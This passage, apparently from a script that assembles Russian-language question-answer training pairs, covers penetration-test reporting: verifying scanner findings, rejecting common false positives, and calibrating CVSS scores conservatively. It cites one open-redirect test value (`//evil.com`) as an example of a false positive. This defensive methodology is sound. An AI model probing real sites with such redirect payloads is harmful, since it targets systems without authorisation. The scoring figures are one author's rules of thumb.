3. Исключение альтернативных объяснений. XSS в ответе — но это JSON с `Content-Type: application/json` и `X-Content-Type-Options: nosniff`? Тогда браузер не выполнит, и это не XSS. SQLi по времени — но задержка совпала с GC/сетью? Повторяю трижды с разными значениями.

4. Оценка влияния. Что реально может сделать атакующий: прочитать чужие данные, выполнить код в браузере жертвы, получить доступ к БД. Если влияние не демонстрируется — понижаю до informational или не включаю.

Типовые ложные срабатывания, которые я отбрасываю:

- `X-Frame-Options` отсутствует, но есть `frame-ancestors` в CSP — защита есть.
- «SQL injection» на 500-й ошибке без разницы в поведении.
- «Open redirect» на `//evil.com`, который приложение нормализует в `/evil.com`.
- «Directory listing» на кастомной 404-странице.
- «Backup file found» на SPA, которая отдаёт `index.html` на любой путь (проверяю `Content-Type` и хеш).

Правило отчёта: в разделе находок только то, что я воспроизвёл лично. Сканерные «возможно» идут в приложение как «требует проверки», с указанием, что именно не подтвердилось.""",
)

add(
    "Как калибровать CVSS, чтобы не раздувать отчёт?",
    """CVSS — это про продемонстрированное влияние, а не про класс уязвимости.

Порядок: сначала фиксирую, что атакующий реально может, потом ставлю метрики.

- `AV`: N — если из интернета; A — если нужен доступ в смежную сеть; L — если нужен локальный доступ; P — если нужен физический.
- `AC`: L — если эксплойт стабильный и без особых условий; H — если нужен тайминг, гонка, специфичная конфигурация или цепочка.
- `PR`: N — без учётки; L — обычный пользователь; H — админ.
- `UI`: R — если нужен клик/действие жертвы (XSS с доставкой, CSRF).
- `S`: C — только если влияние выходит за границу компонента (например, из веб-приложения в ОС).
- `C/I/A`: H — только при подтверждённом широком доступе; L — ограниченное; N — нет влияния.

Практические ориентиры, которых держусь:

- Reflected XSS с доставкой через ссылку → 6.1 (AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N), не 8.8.
- SQLi с чтением БД → 8.6–9.1 в зависимости от того, есть ли запись и нужна ли учётка.
- IDOR на чтение одного объекта → 4.3–5.3, не 7.5.
- Открытый Redis без авторизации → 9.8, потому что запись файлов и RCE реальны, но только если `CONFIG SET` доступен.
- Отсутствие HSTS → 0.0/informational, не 3.1.

Если сомневаюсь между двумя значениями — выбираю нижнее и объясняю в отчёте, чего не хватило для верхнего. Завышенный CVSS ломает доверие ко всему отчёту, а понижение с обоснованием — нормальная практика.

В отчёте всегда показываю вектор строкой и одну строку «почему такие метрики»: `UI:R потому что payload выполняется только после перехода по ссылке`.""",
)
